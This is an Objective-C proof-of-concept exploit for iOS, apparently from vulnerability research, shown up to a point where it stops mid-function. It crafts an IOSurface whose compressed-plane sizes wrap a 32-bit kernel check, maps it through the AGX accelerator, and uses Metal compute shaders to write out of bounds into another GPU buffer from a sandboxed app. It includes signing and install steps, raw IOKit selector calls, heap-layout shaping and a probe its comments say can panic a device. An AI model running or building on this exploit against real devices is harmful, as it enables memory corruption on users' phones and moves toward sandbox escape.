// F1OOB-PoC — IOSurface compressed-plane 32-bit wrap -> AGX/Metal cross-object GPU OOB write.
//
// What this demonstrates:
//   1. A sandboxed app creates an IOSurface whose compressed-plane geometry passes
//      the kernel's multi-slice size check because the check is done in 32-bit:
//          (DataRegionBytesPerSlice + HeaderRegionBytesPerSlice) * SliceCount
//      wraps modulo 2^32 and becomes 0x10000, so a 4 GiB + 64 KiB logical region
//      is accepted for a 64 KiB allocation.
//   2. The IOSurface is handed to the AGX accelerator (selector 8, type 0x82).
//      The AGX resource is built with a 16 MiB length (out+0x28 on this device),
//      while the actual IOSurface allocation is only 64 KiB.
//   3. The same surface is wrapped in a 64 KiB MTLBuffer. The GPU VA of that
//      buffer is the start of the AGX resource's 16 MiB range. A second Metal
//      buffer allocated afterwards is placed inside that range.
//   4. A compute shader writes through the F1 buffer at the victim's GPU address.
//      The write lands in the victim MTLBuffer, proving a cross-object GPU OOB
//      write from a sandboxed app.
//
// This is NOT a kernel R/W primitive:
//   - the write stays inside the app's GPU VA/UAT context;
//   - it can only reach GPU pages that are already mapped in that context;
//   - the 16 MiB span is first-mapping-only on this build and is not guaranteed;
//   - fixed offsets are not portable; target by runtime gpuAddress.
//
// Build (Theos):
//   make ipa
// Sign (zsign):
//   zsign -k cert.p12 -p <pass> -m profile.mobileprovision -o F1OOB-PoC-signed.ipa F1OOB-PoC.ipa
// Install:
//   pymobiledevice3 apps install F1OOB-PoC-signed.ipa
// Run:
//   pymobiledevice3 developer core-device launch-application app.lake9674.aquila8809
// Logs:
//   Documents/F1OOB-PoC/latest.log

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#import <objc/message.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <pthread.h>
#import <string.h>
#import <dlfcn.h>
#import <mach/mach.h>
#import <mach/vm_region.h>

#import "krw/krw.h"
#import "krw/target_profile.h"

static void L(NSString *fmt, ...);

// IOSurfaceAccelerator probe.  The F1 surface declares a 4 GiB header region
// for a 64 KiB allocation.  The only in-kernel consumer we found that reads
// the compressed-plane data/metadata sizes is the M2 scaler path
// (IosaTiledCompressedMemMSR8.cpp / validateCompressedTileBuffers).  Passing
// the F1 surface through the public-ish IOSurfaceAccelerator framework tells
// us whether that path accepts the wrapped geometry or rejects it.
//
// Gated by Documents/run_accel: it can panic a test device.
typedef void *IOSurfaceAcceleratorRef;
typedef kern_return_t (*AccelCreateFn)(CFAllocatorRef, uint32_t, IOSurfaceAcceleratorRef *);
typedef kern_return_t (*AccelTransferFn)(IOSurfaceAcceleratorRef, IOSurfaceRef,
                                         IOSurfaceRef, CFDictionaryRef, void *);
typedef kern_return_t (*AccelTransformFn)(IOSurfaceAcceleratorRef, IOSurfaceRef,
                                          IOSurfaceRef, CFDictionaryRef, void *,
                                          void *, void *, void *);

// —— ACCEL 目的地探针：几何 + 哨兵填充/回读 ——
static void accel_geom_log(const char *tag, IOSurfaceRef s) {
    if (!s) { L(@"[ACCEL] %s geom: null", tag); return; }
    L(@"[ACCEL] %s geom w=%zu h=%zu bpe=%zu bpr=%zu planes=%zu alloc=0x%zx",
      tag, IOSurfaceGetWidth(s), IOSurfaceGetHeight(s),
      IOSurfaceGetBytesPerElement(s), IOSurfaceGetBytesPerRow(s),
      IOSurfaceGetPlaneCount(s), IOSurfaceGetAllocSize(s));
    size_t n = IOSurfaceGetPlaneCount(s);
    for (size_t i = 0; i < n; i++) {
        L(@"[ACCEL] %s plane[%zu] base=%p bpr=%zu h=%zu", tag, i,
          IOSurfaceGetBaseAddressOfPlane(s, i),
          IOSurfaceGetBytesPerRowOfPlane(s, i),
          IOSurfaceGetHeightOfPlane(s, i));
    }
}

static void accel_canary_fill(const char *tag, IOSurfaceRef s, uint8_t v) {
    if (!s) return;
    if (IOSurfaceLock(s, 0, NULL) != KERN_SUCCESS) {
        L(@"[ACCEL] %s canary fill: lock failed", tag);
        return;
    }
    void *b = IOSurfaceGetBaseAddress(s);
    size_t n = IOSurfaceGetAllocSize(s);
    if (b && n) memset(b, v, n);
    IOSurfaceUnlock(s, 0, NULL);
    L(@"[ACCEL] %s canary fill=0x%02x bytes=0x%zx base=%p", tag, v, n, b);
}

static void accel_canary_check(const char *tag, IOSurfaceRef s, uint8_t v) {
    if (!s) return;
    if (IOSurfaceLock(s, 0, NULL) != KERN_SUCCESS) {
        L(@"[ACCEL] %s canary check: lock failed", tag);
        return;
    }
    const uint8_t *b = IOSurfaceGetBaseAddress(s);
    size_t n = IOSurfaceGetAllocSize(s);
    size_t changed = 0, first = 0, last = 0;
    int seen = 0;
    if (b) {
        for (size_t i = 0; i < n; i++) {
            if (b[i] != v) {
                changed++;
                if (!seen) { first = i; seen = 1; }
                last = i;
            }
        }
    }
    IOSurfaceUnlock(s, 0, NULL);
    if (!seen) L(@"[ACCEL] %s canary intact alloc=0x%zx (no byte written)", tag, n);
    else L(@"[ACCEL] %s canary changed=0x%zx/0x%zx first=0x%zx last=0x%zx",
           tag, changed, n, first, last);
}

static void accel_value_count(const char *tag, IOSurfaceRef s, uint8_t v) {
    if (!s) return;
    if (IOSurfaceLock(s, 0, NULL) != KERN_SUCCESS) {
        L(@"[ACCEL] %s value-count: lock failed", tag);
        return;
    }
    const uint8_t *b = IOSurfaceGetBaseAddress(s);
    size_t n = IOSurfaceGetAllocSize(s);
    size_t hits = 0;
    if (b) for (size_t i = 0; i < n; i++) if (b[i] == v) hits++;
    IOSurfaceUnlock(s, 0, NULL);
    L(@"[ACCEL] %s value 0x%02x count=0x%zx/0x%zx", tag, v, hits, n);
}

static void accel_probe(IOSurfaceRef surf) {
    NSString *flag = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/run_accel"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:flag]) {
        L(@"[ACCEL] skipped: %@ absent", flag);
        return;
    }
    void *h = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator", RTLD_LAZY);
    if (!h) { L(@"[ACCEL] dlopen failed: %s", dlerror()); return; }
    AccelCreateFn create = (AccelCreateFn)dlsym(h, "IOSurfaceAcceleratorCreate");
    AccelTransferFn transfer = (AccelTransferFn)dlsym(h, "IOSurfaceAcceleratorTransferSurface");
    AccelTransformFn transform = (AccelTransformFn)dlsym(h, "IOSurfaceAcceleratorTransformSurface");
    L(@"[ACCEL] create=%p transfer=%p transform=%p", create, transfer, transform);
    if (!create || !transfer) { dlclose(h); return; }

    IOSurfaceAcceleratorRef accel = NULL;
    kern_return_t kr = create(kCFAllocatorDefault, 0, &accel);
    L(@"[ACCEL] create -> 0x%x accel=%p", kr, accel);
    if (kr != KERN_SUCCESS || !accel) { dlclose(h); return; }

    // Locking the wrapped surface exercises the CPU-side plane mapping.
    kern_return_t lk = IOSurfaceLock(surf, 0, NULL);
    L(@"[ACCEL] IOSurfaceLock(F1) -> 0x%x", lk);
    if (lk == KERN_SUCCESS) IOSurfaceUnlock(surf, 0, NULL);

    NSDictionary *big = @{
        @"IOSurfaceWidth": @64, @"IOSurfaceHeight": @64,
        @"IOSurfaceBytesPerElement": @4,
        @"IOSurfacePixelFormat": @0x42475241,
        @"IOSurfaceAllocSize": @0x10000
    };
    IOSurfaceRef dst = IOSurfaceCreate((__bridge CFDictionaryRef)big);
    L(@"[ACCEL] dst-big=%p alloc=0x%zx", dst, dst ? IOSurfaceGetAllocSize(dst) : 0);
    if (dst) {
        accel_geom_log("src-F1", surf);
        accel_geom_log("dst-big", dst);
        accel_canary_fill("dst-big", dst, 0x5a);

        // F1 前后相邻页哨兵：同尺寸 surface 若干，记录与 F1 的 VA 关系
        IOSurfaceRef guards[8];
        int gcount = 0;
        for (int gi = 0; gi < 8; gi++) {
            NSDictionary *gp = @{
                @"IOSurfaceWidth": @64, @"IOSurfaceHeight": @64,
                @"IOSurfaceBytesPerElement": @4,
                @"IOSurfacePixelFormat": @0x42475241,
                @"IOSurfaceAllocSize": @0x10000
            };
            IOSurfaceRef g = IOSurfaceCreate((__bridge CFDictionaryRef)gp);
            if (!g) continue;
            uint8_t cv = (uint8_t)(0x60 + gi);
            accel_canary_fill("guard", g, cv);
            L(@"[ACCEL] guard[%d] surf=%p base=%p delta=0x%llx canary=0x%02x", gi, g,
              IOSurfaceGetBaseAddress(g),
              (unsigned long long)((uintptr_t)IOSurfaceGetBaseAddress(g) -
                                   (uintptr_t)IOSurfaceGetBaseAddress(surf)), cv);
            guards[gcount++] = g;
        }

        // 把 F1 的真实 0x10000 填成 0x37：transfer 后看 dst 里有没有原样带过来
        accel_canary_fill("src-F1", surf, 0x37);

        kr = transfer(accel, surf, dst, NULL, NULL);
        L(@"[ACCEL] transfer(F1->big) -> 0x%x", kr);
        if (kr != KERN_SUCCESS) {
            kr = transfer(accel, surf, dst, (__bridge CFDictionaryRef)@{}, NULL);
            L(@"[ACCEL] transfer(F1->big, empty) -> 0x%x", kr);
        }
        accel_canary_check("dst-big", dst, 0x5a);
        accel_value_count("dst-big", dst, 0x37);
        for (int gi = 0; gi < gcount; gi++) {
            char gtag[32];
            snprintf(gtag, sizeof(gtag), "guard[%d]", gi);
            accel_canary_check(gtag, guards[gi], (uint8_t)(0x60 + gi));
        }
        for (int gi = 0; gi < gcount; gi++) CFRelease(guards[gi]);
        CFRelease(dst);
    }

    NSDictionary *normal = @{
        @"IOSurfaceWidth": @64, @"IOSurfaceHeight": @64,
        @"IOSurfaceBytesPerElement": @4,
        @"IOSurfacePixelFormat": @0x42475241
    };
    IOSurfaceRef dst2 = IOSurfaceCreate((__bridge CFDictionaryRef)normal);
    L(@"[ACCEL] dst-normal=%p alloc=0x%zx", dst2, dst2 ? IOSurfaceGetAllocSize(dst2) : 0);
    if (dst2) {
        accel_geom_log("dst-normal", dst2);
        accel_canary_fill("dst-normal", dst2, 0x5a);
        kr = transfer(accel, surf, dst2, NULL, NULL);
        L(@"[ACCEL] transfer(F1->normal) -> 0x%x", kr);
        if (transform) {
            kr = transform(accel, surf, dst2, NULL, NULL, NULL, NULL, NULL);
            L(@"[ACCEL] transform(F1->normal) -> 0x%x", kr);
        }
        accel_canary_check("dst-normal", dst2, 0x5a);
        CFRelease(dst2);
    }

    // accel is intentionally leaked: not guaranteed to be a CFType.
    dlclose(h);
}

extern kern_return_t mach_vm_read_overwrite(vm_map_t target_task,
    mach_vm_address_t address, mach_vm_size_t size,
    mach_vm_address_t data, mach_vm_size_t *outsize);

extern kern_return_t mach_vm_region_recurse(vm_map_t target_task,
    mach_vm_address_t *address, mach_vm_size_t *size, natural_t *nesting_depth,
    vm_region_recurse_info_t info, mach_msg_type_number_t *infoCnt);

static NSString *gDir;
static NSString *gLogPath;
static NSMutableString *gLog;
static pthread_mutex_t gLock = PTHREAD_MUTEX_INITIALIZER;

static void L(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    pthread_mutex_lock(&gLock);
    [gLog appendString:s];
    [gLog appendString:@"\n"];
    [gLog writeToFile:gLogPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
    pthread_mutex_unlock(&gLock);
    NSLog(@"[F1OOB] %@", s);
}

// —— 指纹探针：mach_vm_region_recurse 只有 6 个参数，没有 object_name 出口 ——
static void fingerprint(const char *tag, mach_vm_address_t addr) {
    mach_vm_address_t a = addr;
    mach_vm_size_t sz = 0;
    natural_t depth = 0;
    vm_region_submap_info_data_64_t info;
    memset(&info, 0, sizeof(info));
    mach_msg_type_number_t cnt = VM_REGION_SUBMAP_INFO_COUNT_64;

    kern_return_t kr = mach_vm_region_recurse(
        mach_task_self(), &a, &sz, &depth,
        (vm_region_recurse_info_t)&info, &cnt);

    if (kr != KERN_SUCCESS) {
        L(@"[TAG:%s] addr=0x%llx kr=0x%x", tag, addr, kr);
        return;
    }
    mach_vm_address_t a0 = a;
    mach_vm_size_t sz0 = sz;

    while (info.is_submap && depth < 8) {
        depth++;
        cnt = VM_REGION_SUBMAP_INFO_COUNT_64;
        kr = mach_vm_region_recurse(mach_task_self(), &a, &sz, &depth,
                                    (vm_region_recurse_info_t)&info, &cnt);
        if (kr != KERN_SUCCESS) {
            L(@"[TAG:%s] addr=0x%llx submap_kr=0x%x", tag, addr, kr);
            return;
        }
    }
    L(@"[TAG:%s] addr=0x%llx d0=0x%llx/0x%llx dN=0x%llx/0x%llx "
      @"prot=0x%x maxprot=0x%x user_tag=%u share=%u depth=%u "
      @"resident=%u shared_priv=%u external=%u object_id=%u",
      tag, addr, (unsigned long long)a0, (unsigned long long)sz0,
      (unsigned long long)a, (unsigned long long)sz,
      info.protection, info.max_protection,
      (unsigned)info.user_tag, (unsigned)info.share_mode, (unsigned)depth,
      (unsigned)info.pages_resident, (unsigned)info.pages_shared_now_private,
      (unsigned)info.external_pager, (unsigned)info.object_id);
}

// —— IOSurface base 的 no-copy MTLBuffer 构造，带 16KB 对齐守卫 ——
static id<MTLBuffer> f1_no_copy_buffer(id<MTLDevice> dev, IOSurfaceRef surf) {
    void *base = IOSurfaceGetBaseAddress(surf);
    size_t alloc = IOSurfaceGetAllocSize(surf);
    if (!base || alloc < 0x10000) {
        L(@"[METAL] bad surface base=%p alloc=0x%zx", base, alloc);
        return nil;
    }
    L(@"[METAL] base=%p alloc=0x%zx align16k=%d", base, alloc,
      (int)(((uintptr_t)base) % 0x4000 == 0));

    // 若基址未按 16KB 对齐，优先取 plane 首地址；仍不对齐则明确终止
    if (((uintptr_t)base) % 0x4000 != 0) {
        void *pb = IOSurfaceGetBaseAddressOfPlane(surf, 0);
        L(@"[METAL] base not 16KB aligned, plane0=%p align16k=%d", pb,
          (int)((pb != NULL) && (((uintptr_t)pb) % 0x4000 == 0)));
        if (pb && ((uintptr_t)pb) % 0x4000 == 0) {
            base = pb;
        } else {
            L(@"[METAL] no aligned no-copy base, abort metal path");
            return nil;
        }
    }

    id<MTLBuffer> f1buf = [dev newBufferWithBytesNoCopy:base
                                                 length:0x10000
                                                options:MTLResourceStorageModeShared
                                            deallocator:nil];
    if (!f1buf) {
        L(@"[METAL] f1buf nil (alignment or length rejected), base=%p", base);
        return nil;
    }
    return f1buf;
}

static uint32_t rd32(const void *p) {
    uint32_t v;
    memcpy(&v, p, 4);
    return v;
}

static uint64_t rd64(const void *p) {
    uint64_t v;
    memcpy(&v, p, 8);
    return v;
}

static uint64_t gpu_address(id obj) {
    SEL sel = NSSelectorFromString(@"gpuAddress");
    if (!obj || ![obj respondsToSelector:sel]) return 0;
    return ((uint64_t (*)(id, SEL))objc_msgSend)(obj, sel);
}

// Normal 64x64 BGRA control surface. It is created before the F1 surface so the
// IOSurface ID/allocator state matches the original crash/repro sequence.
static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "</dict></plist>\n";
}

// F1 shape:
//   dataPerSlice   = 0x4000
//   headerPerSlice = 0x40000000
//   slices         = 4
//   (data + header) * slices = 0x100010000 -> 32-bit 0x10000
//   planeSize = 0x10000, so the kernel check passes.
// The true logical region is 0x100010000 (4 GiB + 64 KiB).
static NSString *f1_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
    "<key>IOSurfaceSliceCount</key><integer>4</integer>"
    "<key>IOSurfacePlaneInfo</key><array><dict>"
    "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
    "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
    "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
    "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
    "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
    "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
    "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
    "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
    "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
    "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
    "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
    "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
    "</dict></array></dict></plist>\n";
}

// Raw IOSurfaceRoot selector 0 (the same in-band XML path used by the kernel parser).
static uint32_t create_surface(io_connect_t conn, NSString *xml, const char *tag) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) {
        L(@"[%s] XML too large: %zu", tag, xlen);
        return 0;
    }
    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    size_t isz = 0xc68;
    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    uint32_t sid = isz >= 0x1c ? rd32(info + 0x18) : 0;
    L(@"[%s] sel0=0x%x out=0x%zx id=%u", tag, kr, isz, sid);
    if (kr == KERN_SUCCESS && isz >= 0x78) {
        L(@"[%s] sliceCount=0x%x headerPerSlice=0x%x dataPerSlice=0x%x",
          tag, rd32(info + 0x74), rd32(info + 0x88 + 0x84),
          rd32(info + 0x88 + 0x80));
    }
    free(info);
    return kr == KERN_SUCCESS ? sid : 0;
}

static uint64_t g_agx_out10;

// AGX accelerator selector 8, type 0x82: build a GPU resource from an IOSurface.
// out+0x00 = GPU VA of the resource, out+0x28 = resource length/span.
static uint64_t agx_map(uint32_t sid, uint64_t *span, io_connect_t *out_ac) {
    *span = 0;
    *out_ac = 0;
    io_service_t agx = 0;
    const char *agx_names[] = {
        "AGXAcceleratorG14P",  // A15
        "AGXAcceleratorG18P",  // A19 Pro
        "AGXAcceleratorG13P",
        "AGXAcceleratorG16P",
    };
    for (size_t ai = 0; ai < sizeof(agx_names)/sizeof(agx_names[0]); ai++) {
        agx = IOServiceGetMatchingService(0 /* kIOMainPortDefault (iOS 15+) replaced by 0 */,
                                          IOServiceMatching(agx_names[ai]));
        if (agx) {
            L(@"[AGX] service=%s", agx_names[ai]);
            break;
        }
    }
    if (!agx) {
        L(@"[AGX] no AGXAccelerator service");
        return 0;
    }
    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    L(@"[AGX] IOServiceOpen(type=1) -> 0x%x conn=0x%x", kr, ac);
    if (kr != KERN_SUCCESS) return 0;

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out = calloc(1, 0x1000);
    *(uint32_t *)(in + 0x00) = 0x82;  // resource type
    *(uint32_t *)(in + 0x34) = 0;     // reserved/flags
    *(uint32_t *)(in + 0x38) = sid;   // IOSurface ID
    *(uint32_t *)(in + 0x3c) = 0;     // reserved/flags
    size_t osz = 0x1000;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out, &osz);
    uint64_t ga = rd64(out + 0x00);
    uint64_t sp = rd64(out + 0x28);
    uint64_t obj = rd64(out + 0x10);
    g_agx_out10 = obj;
    L(@"[AGX] sel8=0x%x gpuVA=0x%llx span=0x%llx out10=0x%llx out18=0x%llx",
      kr, ga, sp, obj, rd64(out + 0x18));
    if (obj) {
        uint8_t *buf = calloc(1, 0x200);
        mach_vm_size_t sz = 0x200;
        kern_return_t mr = mach_vm_read_overwrite(mach_task_self(), obj, 0x200,
                                                  (mach_vm_address_t)buf, &sz);
        fingerprint("target", obj);
        L(@"[AGX] vm_read(0x%llx) -> 0x%x size=0x%llx", obj, mr, (unsigned long long)sz);
        if (mr == KERN_SUCCESS) {
            for (size_t o = 0; o < 0x200; o += 8)
                L(@"[AGXOBJ] +0x%03zx = 0x%016llx", o, (unsigned long long)rd64(buf + o));
        }
        free(buf);
    }
    free(in);
    free(out);
    if (kr != KERN_SUCCESS) {
        IOServiceClose(ac);
        return 0;
    }
    *span = sp;
    *out_ac = ac;  // keep open: the resource lives with the connection
    return ga;
}

// Create 32 normal IOSurfaces after F1, fill them with a pattern. They reproduce
// the allocator/VA layout of the original probe; the actual OOB target is the
// Metal victim buffer below.
static int create_iosurface_victims(IOSurfaceRef *victims, int max) {
    int vc = 0;
    for (int i = 0; i < max; i++) {
        NSDictionary *props = @{
            @"IOSurfaceWidth": @64,
            @"IOSurfaceHeight": @64,
            @"IOSurfaceBytesPerElement": @4,
            @"IOSurfacePixelFormat": @0x42475241,
            @"IOSurfaceAllocSize": @0x10000
        };
        IOSurfaceRef v = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (!v) break;
        void *base = IOSurfaceGetBaseAddress(v);
        if (base) {
            uint32_t *p = (uint32_t *)base;
            for (size_t o = 0; o + 4 <= 0x10000; o += 4)
                p[o / 4] = 0x11111111u + (uint32_t)i;
        }
        victims[vc++] = v;
    }
    L(@"[VICTIM] IOSurfaces created=%d", vc);
    return vc;
}

// Core GPU OOB proof.
static void metal_cross_object_write(IOSurfaceRef surf, uint64_t agx_va, uint64_t agx_span) {
    L(@"[METAL] start");
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { L(@"[METAL] no device"); return; }
    L(@"[METAL] device=%@", [dev name]);

    // 64 KiB Metal wrapper around the 64 KiB IOSurface (16KB aligned, plane0 fallback).
    id<MTLBuffer> f1buf = f1_no_copy_buffer(dev, surf);
    if (!f1buf) { L(@"[METAL] f1_no_copy_buffer failed"); return; }
    uint64_t f1ga = gpu_address(f1buf);
    L(@"[METAL] F1 MTLBuffer=%p len=%lu gpuAddress=0x%llx agxVA=0x%llx span=0x%llx",
      f1buf, (unsigned long)f1buf.length, f1ga, agx_va, agx_span);

    // Victim buffer allocated after F1. It is expected to land inside the AGX
    // resource's 16 MiB VA range.
    // Fillers reproduce the VA placement of the original probe: after 15 x 64 KiB
    // allocations the victim lands around +0x100000 from the F1 base.
    id<MTLBuffer> fillers[6];
    for (int fi = 0; fi < 6; fi++) {
        fillers[fi] = [dev newBufferWithLength:0x10000
                                       options:MTLResourceStorageModeShared];
    }
    id<MTLBuffer> victim = [dev newBufferWithLength:0x10000
                                            options:MTLResourceStorageModeShared];
    if (!victim.contents) { L(@"[METAL] victim has no CPU contents"); return; }
    for (size_t o = 0; o + 4 <= 0x10000; o += 4)
        *(uint32_t *)((uint8_t *)victim.contents + o) = 0x42424242u;
    uint64_t victimga = gpu_address(victim);
    L(@"[METAL] victim MTLBuffer=%p len=%lu gpuAddress=0x%llx",
      victim, (unsigned long)victim.length, victimga);

    if (!f1ga || !victimga || victimga <= f1ga) {
        L(@"[METAL] no usable GPU addresses");
        return;
    }
    uint64_t delta = victimga - f1ga;
    L(@"[METAL] delta=0x%llx span=0x%llx inSpan=%s",
      delta, agx_span, (delta < agx_span) ? "yes" : "no");

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void wr(device uint *buf [[buffer(0)]],\n"
        "               constant uint &idx [[buffer(1)]],\n"
        "               constant uint &val [[buffer(2)]]) {\n"
        "  buf[idx] = val;\n"
        "}\n"
        "kernel void rd(device uint *buf [[buffer(0)]],\n"
        "               device uint *out [[buffer(1)]],\n"
        "               constant uint &idx [[buffer(2)]]) {\n"
        "  out[0] = buf[idx];\n"
        "}\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n"
        "kernel void wr64(device ulong *buf [[buffer(0)]],\n"
        "                 constant long &delta [[buffer(1)]],\n"
        "                 constant ulong &val [[buffer(2)]]) {\n"
        "  buf[delta / 8] = val;\n"
        "}\n";
    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { L(@"[METAL] library error=%@", err); return; }
    id<MTLFunction> fwr = [lib newFunctionWithName:@"wr"];
    id<MTLFunction> frd = [lib newFunctionWithName:@"rd"];
    id<MTLFunction> frd64 = [lib newFunctionWithName:@"rd64"];
    id<MTLFunction> fwr64 = [lib newFunctionWithName:@"wr64"];
    id<MTLComputePipelineState> pwr = fwr ? [dev newComputePipelineStateWithFunction:fwr error:&err] : nil;
    id<MTLComputePipelineState> prd = frd ? [dev newComputePipelineStateWithFunction:frd error:&err] : nil;
    id<MTLComputePipelineState> prd64 = frd64 ? [dev newComputePipelineStateWithFunction:frd64 error:&err] : nil;
    id<MTLComputePipelineState> pwr64 = fwr64 ? [dev newComputePipelineStateWithFunction:fwr64 error:&err] : nil;
    if (!pwr || !prd) { L(@"[METAL] pipeline error=%@", err); return; }

    id<MTLBuffer> out = [dev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    id<MTLCommandQueue> q = [dev newCommandQueue];

    if (delta > 0 && delta < 0x10000000) {
        uint32_t idx = (uint32_t)(delta / 4);
        uint32_t marker = 0x43434343u;

        // Pre-touch the victim through its OWN GPU VA. This establishes its
        // pages in the GPU context page table; without this, the F1 access at
        // delta may be silently dropped (see F1OOB_ANALYSIS.md §17.2).
        {
            uint32_t idx0 = 0;
            uint32_t vmark = 0x47474747u;
            id<MTLCommandBuffer> vb = [q commandBuffer];
            id<MTLComputeCommandEncoder> ve = [vb computeCommandEncoder];
            [ve setComputePipelineState:pwr];
            [ve setBuffer:victim offset:0 atIndex:0];
            [ve setBytes:&idx0 length:4 atIndex:1];
            [ve setBytes:&vmark length:4 atIndex:2];
            [ve dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [ve endEncoding];
            [vb commit];
            [vb waitUntilCompleted];
            uint32_t own = 0;
            memcpy(&own, victim.contents, 4);
            L(@"[METAL] VICTIM own-va write status=%lu victim[0]=0x%08x expect=0x%08x",
              (unsigned long)vb.status, own, vmark);
        }

        id<MTLCommandBuffer> wb = [q commandBuffer];
        id<MTLComputeCommandEncoder> we = [wb computeCommandEncoder];
        [we setComputePipelineState:pwr];
        [we setBuffer:f1buf offset:0 atIndex:0];
        [we setBytes:&idx length:4 atIndex:1];
        [we setBytes:&marker length:4 atIndex:2];
        [we dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
        [we endEncoding];
        [wb commit];
        [wb waitUntilCompleted];
        L(@"[METAL] WRITE idx=0x%x marker=0x%08x status=%lu err=%@",
          idx, marker, (unsigned long)wb.status, wb.error);

        uint32_t back = 0;
        memcpy(&back, victim.contents, 4);
        L(@"[METAL] VICTIM[0]=0x%08x", back);
        if (back == marker) {
            L(@"[METAL] *** CROSS-OBJECT GPU OOB WRITE CONFIRMED ***");
        } else {
            L(@"[METAL] no cross-object hit");
        }

        // Restore the victim's first word so the demo is non-destructive.
        uint32_t orig = 0x42424242u;
        id<MTLCommandBuffer> rb = [q commandBuffer];
        id<MTLComputeCommandEncoder> re = [rb computeCommandEncoder];
        [re setComputePipelineState:pwr];
        [re setBuffer:f1buf offset:0 atIndex:0];
        [re setBytes:&idx length:4 atIndex:1];
        [re setBytes:&orig length:4 atIndex:2];
        [re dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
        [re endEncoding];
        [rb commit];
        [rb waitUntilCompleted];
        L(@"[METAL] RESTORE status=%lu err=%@", (unsigned long)rb.status, rb.error);
    }

    // Reference test: fixed 0x20000 offset. This is not portable across boots,
    // but shows whether the page at that offset is backed in this run.
    {
        uint32_t idx = 0x20000 / 4;
        uint32_t marker = 0x41414141u;
        id<MTLCommandBuffer> wb = [q commandBuffer];
        id<MTLComputeCommandEncoder> we = [wb computeCommandEncoder];
        [we setComputePipelineState:pwr];
        [we setBuffer:f1buf offset:0 atIndex:0];
        [we setBytes:&idx length:4 atIndex:1];
        [we setBytes:&marker length:4 atIndex:2];
        [we dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
        [we endEncoding];
        [wb commit];
        [wb waitUntilCompleted];
        uint32_t back = 0;
        id<MTLCommandBuffer> rb = [q commandBuffer];
        id<MTLComputeCommandEncoder> re = [rb computeCommandEncoder];
        [re setComputePipelineState:prd];
        [re setBuffer:f1buf offset:0 atIndex:0];
        [re setBuffer:out offset:0 atIndex:1];
